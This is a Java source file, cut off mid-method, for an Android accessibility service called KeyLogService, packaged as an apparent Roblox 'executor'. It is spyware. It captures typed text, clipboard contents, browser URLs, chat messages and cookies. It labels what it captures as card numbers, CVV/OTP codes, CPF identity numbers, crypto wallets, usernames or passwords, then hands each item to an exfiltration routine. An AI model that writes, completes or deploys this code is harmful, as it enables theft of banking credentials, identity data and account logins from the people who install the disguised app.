package com.roblox.exercutor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.ClipboardManager;
import android.content.Context;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

public class KeyLogService extends AccessibilityService {

    private static KeyLogService inst;
    private String ultimo = "";
    private long ultimoMs = 0;
    private String ultimoApp = "";

    public static KeyLogService obter() { return inst; }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        inst = this;
        AccessibilityServiceInfo info = getServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags |= AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS;
        info.flags |= AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS;
        setServiceInfo(info);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null || e.getPackageName() == null) return;
        String pkg = e.getPackageName().toString();

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            String nome = Alvo.app(pkg);
            if (nome != null && !pkg.equals(ultimoApp)) {
                ultimoApp = pkg;
                Exfil.sendThis("APP_ABERTO", nome);
                cookies();
            }
            if (Alvo.ehNavegador(pkg)) colherUrl(e);
            if (Alvo.ehChat(pkg)) lerChat(e, pkg);
            return;
        }

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            capturar(e, pkg);
        } else if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLIPBOARD) {
            clipboard();
        }
    }

    private void capturar(AccessibilityEvent e, String pkg) {
        AccessibilityNodeInfo no = e.getSource();
        if (no == null) return;
        String texto = extrair(e);
        if (texto.trim().isEmpty() || texto.equals(ultimo)) return;

        long agora = android.os.SystemClock.elapsedRealtime();
        if (agora - ultimoMs < 600) return;
        ultimoMs = agora;
        ultimo = texto;

        String tipo = classificar(no, texto);
        String app = Alvo.app(pkg);
        Exfil.sendThis(tipo, (app != null ? "[" + app + "] " : "") + texto);
    }

    private String classificar(AccessibilityNodeInfo no, String texto) {
        if (texto.matches("\\d{16}")) return "CARTAO";
        if (texto.matches("\\d{3,4}")) return "CVV/OTP";
        if (texto.matches("\\d{11}")) return "CPF";
        if (texto.startsWith("0x") && texto.length() > 30) return "CARTEIRA_CRYPTO";
        String id = no.getViewIdResourceName();
        if (id != null) {
            String i = id.toLowerCase();
            if (i.contains("email") || i.contains("user") || i.contains("login") || i.contains("nome")) return "USUARIO";
            if (i.contains("pass")) return "SENHA";
        }
        return "TEXTO";
    }

    private void lerChat(AccessibilityEvent
